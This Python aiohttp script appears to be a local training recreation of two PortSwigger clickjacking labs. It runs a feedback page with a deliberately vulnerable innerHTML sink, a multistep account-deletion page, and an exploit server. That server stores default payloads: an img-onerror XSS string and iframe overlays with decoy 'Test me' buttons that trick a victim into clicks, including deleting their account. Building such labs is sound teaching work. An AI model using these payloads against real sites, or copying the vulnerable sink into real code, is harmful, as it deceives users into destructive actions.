#!/usr/bin/env python3
"""Local recreations of two PortSwigger clickjacking labs."""

import html
import os
import secrets
from urllib.parse import quote

from aiohttp import web


MODE = os.environ.get("APP_MODE", "dom-xss-target")
PORT = int(os.environ.get("PORT", "3000"))
DOM_TARGET_URL = os.environ.get("DOM_TARGET_URL", "http://localhost:3221")
MULTI_TARGET_URL = os.environ.get("MULTI_TARGET_URL", "http://localhost:3222")

USERS = {"wiener": {"password": "peter"}}
SESSIONS = {}
CSRF_TOKENS = {}
PENDING_CONFIRMATION = set()
DELETED_SESSIONS = set()
SOLVED = False

EXPLOITS = {}
DELIVERED = {}


def token(prefix):
    return f"{prefix}-{secrets.token_urlsafe(12)}"


def page(title, body, *, script=""):
    solved = ""
    if SOLVED:
        solved = "<div class='solved'>✓ Lab solved — the clickjacking flow completed.</div>"

    return f"""<!doctype html>
<html lang='en'>
<head>
  <meta charset='utf-8'>
  <title>{html.escape(title)}</title>
  <style>
    :root {{ color-scheme: light; }}
    * {{ box-sizing: border-box; }}
    body {{ margin: 0; background: #f2f5f7; color: #172b4d; font-family: Arial, sans-serif; }}
    header {{ background: #fff; border-top: 4px solid #ff6633; border-bottom: 1px solid #ccd6dd; }}
    header .header-inner {{ max-width: 1100px; margin: auto; padding: 24px; color: #0d5278; font-size: 25px; font-weight: 700; }}
    main {{ max-width: 1100px; margin: 34px auto; background: #fff; border: 1px solid #ccd6dd; padding: 34px; }}
    a {{ color: #006da8; }}
    label {{ display: block; margin: 15px 0 6px; font-weight: 700; }}
    input, textarea, select {{ width: 100%; max-width: 760px; padding: 11px; border: 1px solid #aebbc4; font: inherit; }}
    textarea {{ min-height: 260px; font-family: Consolas, monospace; font-size: 13px; }}
    button {{ border: 0; background: #ee3d32; color: white; padding: 12px 21px; margin-top: 18px; font-size: 16px; font-weight: 700; cursor: pointer; }}
    .blue {{ background: #0d617f; }}
    .notice, .error, .solved {{ padding: 14px 18px; margin: 18px 0; }}
    .notice {{ background: #edf8f1; border-left: 5px solid #2e8b57; }}
    .error {{ background: #fff0ee; border-left: 5px solid #ee3d32; }}
    .solved {{ background: #eef8f1; border: 1px solid #2e8b57; color: #176b3b; font-weight: 700; }}
    .account-card {{ max-width: 560px; min-height: 620px; padding: 28px; border: 1px solid #ccd6dd; background: #fff; }}
    .account-card h1 {{ margin-top: 0; }}
    .delete-area {{ margin-top: 230px; }}
    .exploit-toolbar {{ background: #172b4d; color: #fff; padding: 12px 16px; margin: -34px -34px 25px; }}
    .exploit-toolbar strong {{ color: #ffb199; }}
  </style>
</head>
<body>
  <header><div class='header-inner'>Web Security Academy Store</div></header>
  <main>{solved}{body}</main>
  {script}
</body>
</html>"""


def json_response(data, status=200):
    return web.json_response(data, status=status)


def current_session(request):
    session = request.cookies.get("session", "")
    return session if session in SESSIONS else None


def reset_state():
    global SOLVED
    SESSIONS.clear()
    CSRF_TOKENS.clear()
    PENDING_CONFIRMATION.clear()
    DELETED_SESSIONS.clear()
    SOLVED = False


async def reset(request):
    reset_state()
    return json_response({"reset": True, "mode": MODE})


async def status(request):
    return json_response({"mode": MODE, "solved": SOLVED})


async def login_page(request):
    body = """<h1>Log in</h1>
<p>Use the training credentials <code>wiener:peter</code>.</p>
<form method='post' action='/login'>
  <label>Username</label><input name='username' value='wiener'>
  <label>Password</label><input name='password' type='password' value='peter'>
  <button>Log in</button>
</form>"""
    return web.Response(text=page("Log in", body), content_type="text/html")


async def login(request):
    data = await request.post()
    if data.get("username") not in USERS or data.get("password") != "peter":
        body = "<h1>Log in</h1><div class='error'>Invalid username or password</div>"
        return web.Response(text=page("Log in", body), status=401, content_type="text/html")

    session = token("session")
    SESSIONS[session] = data["username"]
    response = web.HTTPFound("/my-account")
    response.set_cookie("session", session, httponly=True, samesite="Lax")
    return response


async def dom_feedback(request):
    body = """<section class='account-card'>
  <h1>Submit feedback</h1>
  <p>We value your feedback about our products.</p>
  <label>Name</label><input value='Your name' disabled>
  <label>Email</label><input value='you@example.com' disabled>
  <label>Subject</label><input value='Feedback' disabled>
  <button id='submit-feedback'>Submit feedback</button>
  <div id='feedbackResult' class='notice'>Your feedback will appear here.</div>
</section>
<script>
  const name = new URLSearchParams(window.location.search).get('name') || '';
  const result = document.querySelector('#feedbackResult');
  window.print = () => {
    fetch('/solve', {method: 'POST'}).then(() => {
      result.textContent = 'DOM XSS callback executed.';
      const banner = document.createElement('div');
      banner.className = 'solved';
      banner.textContent = '✓ Lab solved — the clickjacking flow completed.';
      document.querySelector('main').prepend(banner);
    });
  };
  document.querySelector('#submit-feedback').addEventListener('click', () => {
    // VULNERABLE: attacker-controlled URL data reaches innerHTML.
    result.innerHTML = name;
  });
</script>"""
    return web.Response(text=page("Submit feedback", body), content_type="text/html")


async def mark_dom_solved(request):
    global SOLVED
    SOLVED = True
    return json_response({"solved": True})


async def account(request):
    session = current_session(request)
    if not session:
        return web.HTTPFound("/login")
    if session in DELETED_SESSIONS:
        body = "<h1>My account</h1><div class='solved'>Account deleted.</div>"
        return web.Response(text=page("My account", body), content_type="text/html")

    csrf = token("csrf")
    CSRF_TOKENS[session] = csrf
    body = f"""<section class='account-card'>
  <h1>My account</h1>
  <div class='notice'>Logged in as <strong>wiener</strong></div>
  <p>Account settings and security controls.</p>
  <div class='delete-area'>
    <form method='post' action='/delete-account'>
      <input type='hidden' name='csrf' value='{csrf}'>
      <button id='delete-account' type='submit'>Delete account</button>
    </form>
  </div>
</section>"""
    return web.Response(text=page("My account", body), content_type="text/html")


async def delete_account(request):
    session = current_session(request)
    data = await request.post()
    if not session or data.get("csrf") != CSRF_TOKENS.get(session):
        return web.Response(text="Forbidden", status=403)

    PENDING_CONFIRMATION.add(session)
    csrf = token("confirm")
    CSRF_TOKENS[session] = csrf
    body = f"""<section class='account-card'>
  <h1>Confirm account deletion</h1>
  <p>This action cannot be undone. Are you sure?</p>
  <form method='post' action='/delete-account/confirm'>
    <input type='hidden' name='csrf' value='{csrf}'>
    <button id='confirm-delete' type='submit'>Yes</button>
  </form>
</section>"""
    return web.Response(text=page("Confirm account deletion", body), content_type="text/html")


async def confirm_delete(request):
    global SOLVED
    session = current_session(request)
    data = await request.post()
    if not session or session not in PENDING_CONFIRMATION:
        return web.Response(text="Forbidden", status=403)
    if data.get("csrf") != CSRF_TOKENS.get(session):
        return web.Response(text="Forbidden", status=403)

    PENDING_CONFIRMATION.discard(session)
    DELETED_SESSIONS.add(session)
    SOLVED = True
    body = "<h1>My account</h1><div class='solved'>Account deleted successfully.</div>"
    return web.Response(text=page("My account", body), content_type="text/html")


def default_dom_exploit():
    target = f"{DOM_TARGET_URL}/feedback?name={quote('<img src=1 onerror=print()>')}&email=hacker@attacker.test&subject=test&message=test#feedbackResult"
    return f"""<style>
  iframe {{ position: relative; width: 700px; height: 500px; opacity: 0.1; z-index: 2; }}
  div {{ position: absolute; top: 410px; left: 80px; z-index: 1; }}
</style>
<div>Test me</div>
<iframe src="{html.escape(target, quote=True)}"></iframe>"""


def default_multi_exploit():
    return f"""<style>
  iframe {{ position: relative; width: 500px; height: 700px; opacity: 0.1; z-index: 2; }}
  .firstClick, .secondClick {{ position: absolute; top: 330px; left: 50px; z-index: 1; }}
  .secondClick {{ top: 285px; left: 225px; }}
</style>
<div class="firstClick">Test me first</div>
<div class="secondClick">Test me next</div>
<iframe src="{html.escape(MULTI_TARGET_URL + '/my-account', quote=True)}"></iframe>"""


def default_exploit(lab):
    return default_dom_exploit() if lab == "dom-xss" else default_multi_exploit()


async def exploit_home(request):
    lab = request.query.get("lab", "dom-xss")
    body_value = EXPLOITS.get(lab, default_exploit(lab))
    dom_url = f"http://localhost:{os.environ.get('CLICKJACKING_DOM_PORT', '3221')}/feedback"
    multi_url = f"http://localhost:{os.environ.get('CLICKJACKING_MULTI_PORT', '3222')}/my-account"
    body = f"""<div class='exploit-toolbar'><strong>Exploit server</strong> — store HTML and deliver it to the local victim browser</div>
<h1>Exploit server</h1>
<p>Choose the target lab, adjust the iframe alignment while opacity is visible, then store and view the exploit.</p>
<form method='post' action='/store'>
  <label>Target lab</label>
  <select name='lab'>
    <option value='dom-xss' {'selected' if lab == 'dom-xss' else ''}>DOM XSS clickjacking</option>
    <option value='multistep' {'selected' if lab == 'multistep' else ''}>Multistep clickjacking</option>
  </select>
  <label>Body</label>
  <textarea name='body'>{html.escape(body_value)}</textarea>
  <button class='blue'>Store</button>
</form>
<h2>Deliver exploit to victim</h2>
<form method='post' action='/deliver?lab=dom-xss'>
  <button type='submit'>Deliver DOM XSS exploit</button>
</form>
<form method='post' action='/deliver?lab=multistep'>
  <button type='submit'>Deliver multistep exploit</button>
</form>
<p><a href='/view?lab=dom-xss'>View DOM XSS exploit</a> · <a href='/view?lab=multistep'>View multistep exploit</a></p>
<p>Targets: <code>{html.escape(dom_url)}</code> and <code>{html.escape(multi_url)}</code></p>"""
    return web.Response(text=page("Exploit server", body), content_type="text/html")


async def exploit_store(request):
    data = await request.post()
    lab = data.get("lab", "dom-xss")
    EXPLOITS[lab] = data.get("body", default_exploit(lab))
    return web.HTTPFound(f"/?lab={lab}")


async def exploit_view(request):
    lab = request.query.get("lab", "dom-xss")
    body = EXPLOITS.get(lab, default_exploit(lab))
    return web.Response(text=body, content_type="text/html")


async def exploit_deliver(request):
    lab = request.query.get("lab", "dom-xss")
    DELIVERED[lab] = True
    return web.HTTPFound(f"/view?lab={lab}")


async def dispatch(request):
    if request.path == "/reset":
        return await reset(request)

    if MODE == "exploit-server":
        if request.path == "/" and request.method == "GET":
            return await exploit_home(request)
        if request.path == "/store" and request.method == "POST":
            return await exploit_store(request)
        if request.path == "/view" and request.method == "GET":
            return await exploit_view(request)
        if request.path == "/deliver" and request.method == "POST":
            return await exploit_deliver(request)
        return web.Response(text="Not found", status=404)

    if request.path == "/status":
        return await status(request)

    if MODE == "dom-xss-target":
        if request.path == "/feedback" and request.method == "GET":
            return await dom_feedback(request)
        if request.path == "/solve" and request.method == "POST":
            return await mark_dom_solved(request)

    if MODE == "multistep-target":
        if request.path == "/login" and request.method == "GET":
            return await login_page(request)
        if request.path == "/login" and request.method == "POST":
            return await login(request)
        if request.path == "/my-account" and request.method == "GET":
            return await account(request)
        if request.path == "/delete-account" and request.method == "POST":
            return await delete_account(request)
        if request.path == "/delete-account/confirm" and request.method == "POST":
            return await confirm_delete(request)
        if request.path == "/" and request.method == "GET":
            return web.HTTPFound("/login")

    return web.Response(text="Not found", status=404)


app = web.Application()
app.router.add_route("*", "/{tail:.*}", dispatch)


if __name__ == "__main__":
    print(f"[clickjacking] mode={MODE} port={PORT}")
    web.run_app(app, host="0.0.0.0", port=PORT)
